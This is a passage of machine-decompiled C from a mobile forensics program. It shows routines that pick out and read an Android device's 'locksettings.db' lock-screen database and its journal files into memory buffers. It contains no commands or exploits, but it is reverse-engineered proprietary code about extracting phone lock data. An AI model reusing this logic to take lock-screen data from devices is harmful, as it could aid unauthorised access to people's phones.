          *(int *)pQVar2 = *(int *)pQVar2 + -1;
          UNLOCK();
          if (iVar10 == 1) {
            (**(code **)(*(longlong *)pQVar19 + 8))(pQVar19);
          }
        }
      }
    }
    else {
      local_1b8 = QString::fromAscii_helper("locksettings.db-shm",0x13);
      uVar22 = 0;
      pQVar21 = (QString *)&local_1b8;
      iVar10 = QString::compare((QString *)&local_1d8,pQVar21,0);
      QString::~QString((QString *)&local_1b8);
      pQVar19 = pQStack_158;
      if (iVar10 == 0) {
        local_res20 = (undefined8 *)CONCAT71(local_res20._1_7_,1);
        local_170 = local_1f8;
        local_168 = local_1f0;
        if (pQStack_1e0 != (QString *)0x0) {
          LOCK();
          *(int *)(pQStack_1e0 + 8) = *(int *)(pQStack_1e0 + 8) + 1;
          UNLOCK();
        }
        local_160 = local_1e8;
        pQStack_158 = pQStack_1e0;
        if (pQVar19 != (QString *)0x0) {
          LOCK();
          pQVar2 = pQVar19 + 8;
          iVar10 = *(int *)pQVar2;
          *(int *)pQVar2 = *(int *)pQVar2 + -1;
          UNLOCK();
          if (iVar10 == 1) {
            (*(code *)**(undefined8 **)pQVar19)(pQVar19);
            LOCK();
            pQVar2 = pQVar19 + 0xc;
            iVar10 = *(int *)pQVar2;
            *(int *)pQVar2 = *(int *)pQVar2 + -1;
            UNLOCK();
            if (iVar10 == 1) {
              (**(code **)(*(longlong *)pQVar19 + 8))(pQVar19);
            }
          }
        }
      }
      else {
        local_1c8 = QString::fromAscii_helper("locksettings.db-wal",0x13);
        uVar22 = 0;
        pQVar21 = (QString *)&local_1c8;
        iVar10 = QString::compare((QString *)&local_1d8,pQVar21,0);
        QString::~QString((QString *)&local_1c8);
        pQVar19 = pQStack_138;
        if (iVar10 == 0) {
          bVar6 = true;
          local_150 = local_1f8;
          local_148 = local_1f0;
          if (pQStack_1e0 != (QString *)0x0) {
            LOCK();
            *(int *)(pQStack_1e0 + 8) = *(int *)(pQStack_1e0 + 8) + 1;
            UNLOCK();
          }
          local_140 = local_1e8;
          pQStack_138 = pQStack_1e0;
          if (pQVar19 != (QString *)0x0) {
            LOCK();
            pQVar2 = pQVar19 + 8;
            iVar10 = *(int *)pQVar2;
            *(int *)pQVar2 = *(int *)pQVar2 + -1;
            UNLOCK();
            if (iVar10 == 1) {
              (*(code *)**(undefined8 **)pQVar19)(pQVar19);
              LOCK();
              pQVar2 = pQVar19 + 0xc;
              iVar10 = *(int *)pQVar2;
              *(int *)pQVar2 = *(int *)pQVar2 + -1;
              UNLOCK();
              if (iVar10 == 1) {
                (**(code **)(*(longlong *)pQVar19 + 8))(pQVar19);
              }
            }
          }
        }
        else {
          local_208 = QString::fromAscii_helper("locksettings.db-journal",0x17);
          uVar22 = 0;
          pQVar21 = (QString *)&local_208;
          iVar10 = QString::compare((QString *)&local_1d8,pQVar21,0);
          QString::~QString((QString *)&local_208);
          pQVar19 = pQStack_178;
          if (iVar10 == 0) {
            bVar7 = true;
            local_190 = local_1f8;
            local_188 = local_1f0;
            if (pQStack_1e0 != (QString *)0x0) {
              LOCK();
              *(int *)(pQStack_1e0 + 8) = *(int *)(pQStack_1e0 + 8) + 1;
              UNLOCK();
            }
            local_180 = local_1e8;
            pQStack_178 = pQStack_1e0;
            pQVar21 = pQStack_1e0;
            if (pQVar19 != (QString *)0x0) {
              FUN_1400ec010((longlong *)pQVar19);
            }
          }
        }
      }
    }
    QString::~QString((QString *)&local_1d8);
    pQVar19 = pQStack_1e0;
    if (pQStack_1e0 != (QString *)0x0) {
      LOCK();
      pQVar2 = pQStack_1e0 + 8;
      iVar10 = *(int *)pQVar2;
      *(int *)pQVar2 = *(int *)pQVar2 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (*(code *)**(undefined8 **)pQStack_1e0)(pQStack_1e0);
        LOCK();
        pQVar2 = pQVar19 + 0xc;
        iVar10 = *(int *)pQVar2;
        *(int *)pQVar2 = *(int *)pQVar2 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*(longlong *)pQVar19 + 8))(pQVar19);
        }
      }
    }
  }
  if (bVar5) {
    QString::QString(local_108);
    local_100 = 0;
    local_f8 = (longlong *)0x0;
    QString::QString(local_f0);
    local_e8 = 0;
    plStack_e0 = (longlong *)0x0;
    QString::QString(local_d8);
    local_d0 = 0;
    local_c8 = (longlong *)0x0;
    QString::QString(local_c0);
    local_b8 = 0;
    plStack_b0 = (longlong *)0x0;
    FUN_140301020(local_a8);
    local_a8[0] = qdrvman::CByteArrayOutputStream::vftable;
    QByteArray::QByteArray(local_90);
    plVar11 = (longlong *)FUN_140111d50(param_3,pQVar21,uVar22,pcVar23);
    pppuVar24 = local_a8;
    puVar13 = (undefined8 *)FUN_140bbca10(plVar11,&local_208,(longlong *)&local_130,pppuVar24);
    (**(code **)(*(longlong *)*puVar13 + 0xa8))();
    plVar11 = local_200;
    if (local_200 != (longlong *)0x0) {
      LOCK();
      plVar4 = local_200 + 1;
      lVar8 = *plVar4;
      *(int *)plVar4 = (int)*plVar4 + -1;
      UNLOCK();
      if ((int)lVar8 == 1) {
        (**(code **)*local_200)(local_200);
        LOCK();
        piVar1 = (int *)((longlong)plVar11 + 0xc);
        iVar10 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*plVar11 + 8))(plVar11);
        }
      }
    }
    QString::operator=(local_108,"locksettings.db");
    QByteArray::QByteArray((QByteArray *)&local_1c8,local_90);
    sVar20 = (size_t)*(int *)(local_1c8 + 4);
    QByteArray::QByteArray((QByteArray *)&local_208,local_90);
    pvVar16 = QByteArray::operator_void_const____ptr64((QByteArray *)&local_208);
    puVar13 = FUN_1411de900(&local_1d8,pvVar16,sVar20);
    plVar11 = local_f8;
    if (puVar13[1] != 0) {
      LOCK();
      piVar1 = (int *)(puVar13[1] + 8);
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    plVar4 = (longlong *)puVar13[1];
    local_100 = *puVar13;
    if (local_f8 != (longlong *)0x0) {
      LOCK();
      plVar3 = local_f8 + 1;
      lVar8 = *plVar3;
      *(int *)plVar3 = (int)*plVar3 + -1;
      UNLOCK();
      if ((int)lVar8 == 1) {
        puVar13 = (undefined8 *)*local_f8;
        local_f8 = plVar4;
        (*(code *)*puVar13)(plVar11);
        LOCK();
        piVar1 = (int *)((longlong)plVar11 + 0xc);
        iVar10 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        plVar4 = local_f8;
        if (iVar10 == 1) {
          (**(code **)(*plVar11 + 8))(plVar11);
          plVar4 = local_f8;
        }
      }
    }
    local_f8 = plVar4;
    if (local_1d0 != (longlong *)0x0) {
      LOCK();
      plVar11 = local_1d0 + 1;
      lVar8 = *plVar11;
      *(int *)plVar11 = (int)*plVar11 + -1;
      UNLOCK();
      if ((int)lVar8 == 1) {
        (**(code **)*local_1d0)(local_1d0);
        LOCK();
        piVar1 = (int *)((longlong)local_1d0 + 0xc);
        iVar10 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*local_1d0 + 8))(local_1d0);
        }
      }
    }
    QByteArray::~QByteArray((QByteArray *)&local_208);
    QByteArray::~QByteArray((QByteArray *)&local_1c8);
    if (local_res20._0_1_ != (QByteArray)0x0) {
      FUN_140301020(&local_1f8);
      local_1f8 = qdrvman::CByteArrayOutputStream::vftable;
      QByteArray::QByteArray((QByteArray *)&pQStack_1e0);
      plVar11 = (longlong *)FUN_140111d50(param_3,pvVar16,sVar20,pppuVar24);
      pppuVar24 = &local_1f8;
      puVar13 = (undefined8 *)FUN_140bbca10(plVar11,&local_208,(longlong *)&local_170,pppuVar24);
      (**(code **)(*(longlong *)*puVar13 + 0xa8))();
      plVar11 = local_200;
      if (local_200 != (longlong *)0x0) {
        LOCK();
        plVar4 = local_200 + 1;
        lVar8 = *plVar4;
        *(int *)plVar4 = (int)*plVar4 + -1;
        UNLOCK();
        if ((int)lVar8 == 1) {
          (**(code **)*local_200)(local_200);
          LOCK();
          piVar1 = (int *)((longlong)plVar11 + 0xc);
          iVar10 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          if (iVar10 == 1) {
            (**(code **)(*plVar11 + 8))(plVar11);
          }
        }
      }
      QString::operator=(local_d8,"locksettings.db-shm");
      QByteArray::QByteArray((QByteArray *)&local_208,(QByteArray *)&pQStack_1e0);
      sVar20 = (size_t)*(int *)(local_208 + 4);
      QByteArray::QByteArray((QByteArray *)&local_res20,(QByteArray *)&pQStack_1e0);
      pvVar16 = QByteArray::operator_void_const____ptr64((QByteArray *)&local_res20);
      puVar13 = FUN_1411de900(&local_1c8,pvVar16,sVar20);
      plVar11 = local_c8;
      if (puVar13[1] != 0) {
        LOCK();
        piVar1 = (int *)(puVar13[1] + 8);
        *piVar1 = *piVar1 + 1;
        UNLOCK();
      }
      plVar4 = (longlong *)puVar13[1];
      local_d0 = *puVar13;
      if (local_c8 != (longlong *)0x0) {
        LOCK();
        plVar3 = local_c8 + 1;
        lVar8 = *plVar3;
        *(int *)plVar3 = (int)*plVar3 + -1;
        UNLOCK();
        if ((int)lVar8 == 1) {
          puVar13 = (undefined8 *)*local_c8;
          local_c8 = plVar4;
          (*(code *)*puVar13)(plVar11);
          LOCK();
          piVar1 = (int *)((longlong)plVar11 + 0xc);
          iVar10 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          plVar4 = local_c8;
          if (iVar10 == 1) {
            (**(code **)(*plVar11 + 8))(plVar11);
            plVar4 = local_c8;
          }
        }
      }
      local_c8 = plVar4;
      plVar11 = local_1c0;
      if (local_1c0 != (longlong *)0x0) {
        LOCK();
        plVar4 = local_1c0 + 1;
        lVar8 = *plVar4;
        *(int *)plVar4 = (int)*plVar4 + -1;
        UNLOCK();
        if ((int)lVar8 == 1) {
          (**(code **)*local_1c0)(local_1c0);
          LOCK();
          piVar1 = (int *)((longlong)plVar11 + 0xc);
          iVar10 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          if (iVar10 == 1) {
            (**(code **)(*plVar11 + 8))(plVar11);
          }
        }
      }
      QByteArray::~QByteArray((QByteArray *)&local_res20);
      QByteArray::~QByteArray((QByteArray *)&local_208);
      QByteArray::~QByteArray((QByteArray *)&pQStack_1e0);
      FUN_140301040(&local_1f8);
    }
    if (bVar6) {
      FUN_140301020(&local_1f8);
      local_1f8 = qdrvman::CByteArrayOutputStream::vftable;
      QByteArray::QByteArray((QByteArray *)&pQStack_1e0);
      plVar11 = (longlong *)FUN_140111d50(param_3,pvVar16,sVar20,pppuVar24);
      pppuVar24 = &local_1f8;
      puVar13 = (undefined8 *)FUN_140bbca10(plVar11,&local_208,(longlong *)&local_150,pppuVar24);
      (**(code **)(*(longlong *)*puVar13 + 0xa8))();
      plVar11 = local_200;
      if (local_200 != (longlong *)0x0) {
        LOCK();
        plVar4 = local_200 + 1;
        lVar8 = *plVar4;
        *(int *)plVar4 = (int)*plVar4 + -1;
        UNLOCK();
        if ((int)lVar8 == 1) {
          (**(code **)*local_200)(local_200);
          LOCK();
          piVar1 = (int *)((longlong)plVar11 + 0xc);
          iVar10 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          if (iVar10 == 1) {
            (**(code **)(*plVar11 + 8))(plVar11);
          }
        }
      }
      QString::operator=(local_c0,"locksettings.db-wal");
      QByteArray::QByteArray((QByteArray *)&local_208,(QByteArray *)&pQStack_1e0);
      sVar20 = (size_t)*(int *)(local_208 + 4);
      QByteArray::QByteArray((QByteArray *)&local_res20,(QByteArray *)&pQStack_1e0);
      pvVar16 = QByteArray::operator_void_const____ptr64((QByteArray *)&local_res20);
      puVar13 = FUN_1411de900(&local_1c8,pvVar16,sVar20);
      plVar11 = plStack_b0;
      if (puVar13[1] != 0) {
        LOCK();
        piVar1 = (int *)(puVar13[1] + 8);
        *piVar1 = *piVar1 + 1;
        UNLOCK();
      }
      plVar4 = (longlong *)puVar13[1];
      local_b8 = *puVar13;
      if (plStack_b0 != (longlong *)0x0) {
        LOCK();
        plVar3 = plStack_b0 + 1;
        lVar8 = *plVar3;
        *(int *)plVar3 = (int)*plVar3 + -1;
        UNLOCK();
        if ((int)lVar8 == 1) {
          puVar13 = (undefined8 *)*plStack_b0;
          plStack_b0 = plVar4;
          (*(code *)*puVar13)(plVar11);
          LOCK();
          piVar1 = (int *)((longlong)plVar11 + 0xc);
          iVar10 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          plVar4 = plStack_b0;
          if (iVar10 == 1) {
            (**(code **)(*plVar11 + 8))(plVar11);
            plVar4 = plStack_b0;
          }
        }
      }
      plStack_b0 = plVar4;
      plVar11 = local_1c0;
      if (local_1c0 != (longlong *)0x0) {
        LOCK();
        plVar4 = local_1c0 + 1;
        lVar8 = *plVar4;
        *(int *)plVar4 = (int)*plVar4 + -1;
        UNLOCK();
        if ((int)lVar8 == 1) {
          (**(code **)*local_1c0)(local_1c0);
          LOCK();
          piVar1 = (int *)((longlong)plVar11 + 0xc);
          iVar10 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          if (iVar10 == 1) {
            (**(code **)(*plVar11 + 8))(plVar11);
          }
        }
      }
      QByteArray::~QByteArray((QByteArray *)&local_res20);
      QByteArray::~QByteArray((QByteArray *)&local_208);
      QByteArray::~QByteArray((QByteArray *)&pQStack_1e0);
      FUN_140301040(&local_1f8);
    }
    if (bVar7) {
      FUN_140301020(&local_1f8);
      local_1f8 = qdrvman::CByteArrayOutputStream::vftable;
      QByteArray::QByteArray((QByteArray *)&pQStack_1e0);
      plVar11 = (longlong *)FUN_140111d50(param_3,pvVar16,sVar20,pppuVar24);
      puVar13 = (undefined8 *)FUN_140bbca10(plVar11,&local_208,(longlong *)&local_190,&local_1f8);
      (**(code **)(*(longlong *)*puVar13 + 0xa8))();
      if (local_200 != (longlong *)0x0) {
        LOCK();
        plVar11 = local_200 + 1;
        lVar8 = *plVar11;
        *(int *)plVar11 = (int)*plVar11 + -1;
        UNLOCK();
        if ((int)lVar8 == 1) {
          (**(code **)*local_200)(local_200);
          LOCK();
          piVar1 = (int *)((longlong)local_200 + 0xc);
          iVar10 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          if (iVar10 == 1) {
            (**(code **)(*local_200 + 8))(local_200);
          }
        }
      }
      QString::operator=(local_f0,"locksettings.db-journal");
      QByteArray::QByteArray((QByteArray *)&local_208,(QByteArray *)&pQStack_1e0);
      iVar10 = *(int *)(local_208 + 4);
      QByteArray::QByteArray((QByteArray *)&local_res20,(QByteArray *)&pQStack_1e0);
      pvVar16 = QByteArray::operator_void_const____ptr64((QByteArray *)&local_res20);
      puVar13 = FUN_1411de900(&local_1c8,pvVar16,(longlong)iVar10);
      plVar11 = plStack_e0;
      if (puVar13[1] != 0) {
        LOCK();
        piVar1 = (int *)(puVar13[1] + 8);
        *piVar1 = *piVar1 + 1;
        UNLOCK();
      }
      plVar4 = (longlong *)puVar13[1];
      local_e8 = *puVar13;
      if (plStack_e0 != (longlong *)0x0) {
        LOCK();
        plVar3 = plStack_e0 + 1;
        lVar8 = *plVar3;
        *(int *)plVar3 = (int)*plVar3 + -1;
        UNLOCK();
        if ((int)lVar8 == 1) {
          puVar13 = (undefined8 *)*plStack_e0;
          plStack_e0 = plVar4;
          (*(code *)*puVar13)(plVar11);
          LOCK();
          piVar1 = (int *)((longlong)plVar11 + 0xc);
          iVar10 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          plVar4 = plStack_e0;
          if (iVar10 == 1) {
            (**(code **)(*plVar11 + 8))(plVar11);
            plVar4 = plStack_e0;
          }
        }
      }
      plStack_e0 = plVar4;
      if (local_1c0 != (longlong *)0x0) {
        LOCK();
        plVar11 = local_1c0 + 1;
        lVar8 = *plVar11;
        *(int *)plVar11 = (int)*plVar11 + -1;
        UNLOCK();
        if ((int)lVar8 == 1) {
          (**(code **)*local_1c0)(local_1c0);
          LOCK();
          piVar1 = (int *)((longlong)local_1c0 + 0xc);
          iVar10 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          if (iVar10 == 1) {
            (**(code **)(*local_1c0 + 8))(local_1c0);
          }
        }
      }
      QByteArray::~QByteArray((QByteArray *)&local_res20);
      QByteArray::~QByteArray((QByteArray *)&local_208);
      QByteArray::~QByteArray((QByteArray *)&pQStack_1e0);
      FUN_140301040(&local_1f8);
    }
    puVar17 = (undefined8 *)FUN_140e361a4(0x40);
    puVar13 = puVar18;
    local_res20 = puVar17;
    if (puVar17 != (undefined8 *)0x0) {
      FUN_1405e5850((undefined4 *)&local_208,0);
      local_1b0 = 2;
      puVar18 = FUN_1405dbb40(puVar17,(QByteArray *)local_108,(undefined4 *)&local_208);
      puVar13 = (undefined8 *)0x2;
    }
    *param_2 = puVar18;
    if (puVar13 != (undefined8 *)0x0) {
      FUN_1405e5860((longlong)&local_208);
    }
    QByteArray::~QByteArray(local_90);
    FUN_140301040(local_a8);
    plVar11 = plStack_b0;
    if (plStack_b0 != (longlong *)0x0) {
      LOCK();
      plVar4 = plStack_b0 + 1;
      lVar8 = *plVar4;
      *(int *)plVar4 = (int)*plVar4 + -1;
      UNLOCK();
      if ((int)lVar8 == 1) {
        (**(code **)*plStack_b0)(plStack_b0);
        LOCK();
        piVar1 = (int *)((longlong)plVar11 + 0xc);
        iVar10 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*plVar11 + 8))(plVar11);
        }
      }
    }
    QString::~QString(local_c0);
    plVar11 = local_c8;
    if (local_c8 != (longlong *)0x0) {
      LOCK();
      plVar4 = local_c8 + 1;
      lVar8 = *plVar4;
      *(int *)plVar4 = (int)*plVar4 + -1;
      UNLOCK();
      if ((int)lVar8 == 1) {
        (**(code **)*local_c8)(local_c8);
        LOCK();
        piVar1 = (int *)((longlong)plVar11 + 0xc);
        iVar10 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*plVar11 + 8))(plVar11);
        }
      }
    }
    QString::~QString(local_d8);
    plVar11 = plStack_e0;
    if (plStack_e0 != (longlong *)0x0) {
      LOCK();
      plVar4 = plStack_e0 + 1;
      lVar8 = *plVar4;
      *(int *)plVar4 = (int)*plVar4 + -1;
      UNLOCK();
      if ((int)lVar8 == 1) {
        (**(code **)*plStack_e0)(plStack_e0);
        LOCK();
        piVar1 = (int *)((longlong)plVar11 + 0xc);
        iVar10 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*plVar11 + 8))(plVar11);
        }
      }
    }
    QString::~QString(local_f0);
    plVar11 = local_f8;
    if (local_f8 != (longlong *)0x0) {
      LOCK();
      plVar4 = local_f8 + 1;
      lVar8 = *plVar4;
      *(int *)plVar4 = (int)*plVar4 + -1;
      UNLOCK();
      if ((int)lVar8 == 1) {
        (**(code **)*local_f8)(local_f8);
        LOCK();
        piVar1 = (int *)((longlong)plVar11 + 0xc);
        iVar10 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*plVar11 + 8))(plVar11);
        }
      }
    }
    QString::~QString(local_108);
    if (*(int *)local_210 != 0) {
      if (*(int *)local_210 == -1) goto LAB_140412c69;
      LOCK();
      *(int *)local_210 = *(int *)local_210 + -1;
      UNLOCK();
      if (*(int *)local_210 != 0) goto LAB_140412c69;
    }
    FUN_14015be10(&local_210,local_210);
LAB_140412c69:
    pQVar21 = pQStack_178;
    if (pQStack_178 != (QString *)0x0) {
      LOCK();
      pQVar19 = pQStack_178 + 8;
      iVar10 = *(int *)pQVar19;
      *(int *)pQVar19 = *(int *)pQVar19 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (*(code *)**(undefined8 **)pQStack_178)(pQStack_178);
        LOCK();
        pQVar19 = pQVar21 + 0xc;
        iVar10 = *(int *)pQVar19;
        *(int *)pQVar19 = *(int *)pQVar19 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*(longlong *)pQVar21 + 8))(pQVar21);
        }
      }
    }
    pQVar21 = pQStack_158;
    if (pQStack_158 != (QString *)0x0) {
      LOCK();
      pQVar19 = pQStack_158 + 8;
      iVar10 = *(int *)pQVar19;
      *(int *)pQVar19 = *(int *)pQVar19 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (*(code *)**(undefined8 **)pQStack_158)(pQStack_158);
        LOCK();
        pQVar19 = pQVar21 + 0xc;
        iVar10 = *(int *)pQVar19;
        *(int *)pQVar19 = *(int *)pQVar19 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*(longlong *)pQVar21 + 8))(pQVar21);
        }
      }
    }
    pQVar21 = pQStack_138;
    if (pQStack_138 != (QString *)0x0) {
      LOCK();
      pQVar19 = pQStack_138 + 8;
      iVar10 = *(int *)pQVar19;
      *(int *)pQVar19 = *(int *)pQVar19 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (*(code *)**(undefined8 **)pQStack_138)(pQStack_138);
        LOCK();
        pQVar19 = pQVar21 + 0xc;
        iVar10 = *(int *)pQVar19;
        *(int *)pQVar19 = *(int *)pQVar19 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*(longlong *)pQVar21 + 8))(pQVar21);
        }
      }
    }
    pQVar21 = pQStack_118;
    if (pQStack_118 != (QString *)0x0) {
      LOCK();
      pQVar19 = pQStack_118 + 8;
      iVar10 = *(int *)pQVar19;
      *(int *)pQVar19 = *(int *)pQVar19 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (*(code *)**(undefined8 **)pQStack_118)(pQStack_118);
        LOCK();
        pQVar19 = pQVar21 + 0xc;
        iVar10 = *(int *)pQVar19;
        *(int *)pQVar19 = *(int *)pQVar19 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (**(code **)(*(longlong *)pQVar21 + 8))(pQVar21);
        }
      }
    }
    plVar11 = (longlong *)param_3[1];
    if (plVar11 == (longlong *)0x0) {
      return param_2;
    }
    LOCK();
    plVar4 = plVar11 + 1;
    lVar8 = *plVar4;
    *(int *)plVar4 = (int)*plVar4 + -1;
    UNLOCK();
    if ((int)lVar8 != 1) {
      return param_2;
    }
    (**(code **)*plVar11)(plVar11);
    LOCK();
    piVar1 = (int *)((longlong)plVar11 + 0xc);
    iVar10 = *piVar1;
    *piVar1 = *piVar1 + -1;
    UNLOCK();
    if (iVar10 != 1) {
      return param_2;
    }
    (**(code **)(*plVar11 + 8))(plVar11);
    return param_2;
  }
  *param_2 = 0;
  if (*(int *)local_210 != 0) {
    if (*(int *)local_210 == -1) goto LAB_140412242;
    LOCK();
    *(int *)local_210 = *(int *)local_210 + -1;
    UNLOCK();
    if (*(int *)local_210 != 0) goto LAB_140412242;
  }
  FUN_14015be10(&local_210,local_210);
LAB_140412242:
  pQVar21 = pQStack_178;
  if (pQStack_178 != (QString *)0x0) {
    LOCK();
    pQVar19 = pQStack_178 + 8;
    iVar10 = *(int *)pQVar19;
    *(int *)pQVar19 = *(int *)pQVar19 + -1;
    UNLOCK();
    if (iVar10 == 1) {
      (*(code *)**(undefined8 **)pQStack_178)(pQStack_178);
      LOCK();
      pQVar19 = pQVar21 + 0xc;
      iVar10 = *(int *)pQVar19;
      *(int *)pQVar19 = *(int *)pQVar19 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (**(code **)(*(longlong *)pQVar21 + 8))(pQVar21);
      }
    }
  }
  pQVar21 = pQStack_158;
  if (pQStack_158 != (QString *)0x0) {
    LOCK();
    pQVar19 = pQStack_158 + 8;
    iVar10 = *(int *)pQVar19;
    *(int *)pQVar19 = *(int *)pQVar19 + -1;
    UNLOCK();
    if (iVar10 == 1) {
      (*(code *)**(undefined8 **)pQStack_158)(pQStack_158);
      LOCK();
      pQVar19 = pQVar21 + 0xc;
      iVar10 = *(int *)pQVar19;
      *(int *)pQVar19 = *(int *)pQVar19 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (**(code **)(*(longlong *)pQVar21 + 8))(pQVar21);
      }
    }
  }
  pQVar21 = pQStack_138;
  if (pQStack_138 != (QString *)0x0) {
    LOCK();
    pQVar19 = pQStack_138 + 8;
    iVar10 = *(int *)pQVar19;
    *(int *)pQVar19 = *(int *)pQVar19 + -1;
    UNLOCK();
    if (iVar10 == 1) {
      (*(code *)**(undefined8 **)pQStack_138)(pQStack_138);
      LOCK();
      pQVar19 = pQVar21 + 0xc;
      iVar10 = *(int *)pQVar19;
      *(int *)pQVar19 = *(int *)pQVar19 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (**(code **)(*(longlong *)pQVar21 + 8))(pQVar21);
      }
    }
  }
  pQVar21 = pQStack_118;
  if (pQStack_118 != (QString *)0x0) {
    LOCK();
    pQVar19 = pQStack_118 + 8;
    iVar10 = *(int *)pQVar19;
    *(int *)pQVar19 = *(int *)pQVar19 + -1;
    UNLOCK();
    if (iVar10 == 1) {
      (*(code *)**(undefined8 **)pQStack_118)(pQStack_118);
      LOCK();
      pQVar19 = pQVar21 + 0xc;
      iVar10 = *(int *)pQVar19;
      *(int *)pQVar19 = *(int *)pQVar19 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (**(code **)(*(longlong *)pQVar21 + 8))(pQVar21);
      }
    }
  }
  plVar11 = (longlong *)param_3[1];
  if (plVar11 != (longlong *)0x0) {
    LOCK();
    plVar4 = plVar11 + 1;
    lVar8 = *plVar4;
    *(int *)plVar4 = (int)*plVar4 + -1;
    UNLOCK();
    if ((int)lVar8 == 1) {
      (**(code **)*plVar11)(plVar11);
      LOCK();
      piVar1 = (int *)((longlong)plVar11 + 0xc);
      iVar10 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (**(code **)(*plVar11 + 8))(plVar11);
      }
    }
  }
  return param_2;
}


/* [VA: 0x140412dc0 | MOBILeditForensic.exe.c:667620] */
ulonglong FUN_140412dc0(undefined8 param_1,undefined8 *param_2,int param_3,undefined8 param_4)

{
  int *piVar1;
  uint *puVar2;
  uint uVar3;
  int iVar4;
  longlong *plVar5;
  undefined8 *puVar6;
  undefined8 *puVar7;
  QString *pQVar8;
  ulonglong extraout_RAX;
  ulonglong uVar9;
  QString local_e8 [8];
  QString local_e0 [8];
  undefined8 *local_d8;
  QString local_d0 [8];
  undefined ***local_c8;
  undefined8 uStack_c0;
  undefined ***local_b8;
  undefined **local_b0;
  undefined8 local_a8;
  undefined ***local_78;
  undefined **local_70 [7];
  undefined ***local_38;
  
  if (param_2[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_2[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_c8 = (undefined ***)*param_2;
  uStack_c0 = param_2[1];
  puVar7 = FUN_140411ae0(param_1,&local_d8,(longlong *)&local_c8,param_4);
  puVar6 = local_d8;
  if (local_d8 == (undefined8 *)0x0) {
    plVar5 = (longlong *)param_2[1];
    if (plVar5 != (longlong *)0x0) {
      LOCK();
      puVar2 = (uint *)(plVar5 + 1);
      uVar3 = *puVar2;
      puVar7 = (undefined8 *)(ulonglong)uVar3;
      *puVar2 = *puVar2 - 1;
      UNLOCK();
      if (uVar3 == 1) {
        puVar7 = (undefined8 *)(**(code **)*plVar5)(plVar5);
        LOCK();
        piVar1 = (int *)((longlong)plVar5 + 0xc);
        iVar4 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar4 == 1) {
          puVar7 = (undefined8 *)(**(code **)(*plVar5 + 8))(plVar5);
        }
      }
    }
    uVar9 = (ulonglong)puVar7 & 0xffffffffffffff00;
  }
  else {
    local_b8 = &local_b0;
    local_b0 = std::_Func_impl_no_alloc<>::vftable;
    local_78 = &local_b0;
    local_c8 = local_70;
    local_70[0] = std::_Func_impl_no_alloc<>::vftable;
    local_38 = local_70;
    local_a8 = param_1;
    pQVar8 = (QString *)QString::number((uint)local_e0,param_3);
    QString::fromUtf8((char *)local_e8,0x41cece88);
    QString::append(local_e8,pQVar8);
    pQVar8 = FUN_140104050(local_d0,local_e8,0x41cece60);
    FUN_1405de890((longlong)puVar6,pQVar8,(longlong *)local_70,(longlong *)&local_b0);
    QString::~QString(local_e8);
    QString::~QString(local_e0);
    puVar6 = local_d8;
    local_c8 = &local_b0;
    local_b0 = std::_Func_impl_no_alloc<>::vftable;
    local_78 = &local_b0;
    local_b8 = local_70;
    local_70[0] = std::_Func_impl_no_alloc<>::vftable;
    local_38 = local_70;
    local_a8 = param_1;
    pQVar8 = (QString *)QString::number((uint)local_d0,param_3);
    QString::fromUtf8((char *)local_e8,0x41cece88);
    QString::append(local_e8,pQVar8);
    pQVar8 = FUN_140104050(local_e0,local_e8,0x41cecec0);
    FUN_1405de890((longlong)puVar6,pQVar8,(longlong *)local_70,(longlong *)&local_b0);
    QString::~QString(local_e8);
    QString::~QString(local_d0);
    uVar9 = extraout_RAX;
    if (local_d8 != (undefined8 *)0x0) {
      uVar9 = (**(code **)*local_d8)(local_d8,1);
    }
    plVar5 = (longlong *)param_2[1];
    if (plVar5 != (longlong *)0x0) {
      LOCK();
      puVar2 = (uint *)(plVar5 + 1);
      uVar3 = *puVar2;
      uVar9 = (ulonglong)uVar3;
      *puVar2 = *puVar2 - 1;
      UNLOCK();
      if (uVar3 == 1) {
        uVar9 = (**(code **)*plVar5)(plVar5);
        LOCK();
        piVar1 = (int *)((longlong)plVar5 + 0xc);
        iVar4 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar4 == 1) {
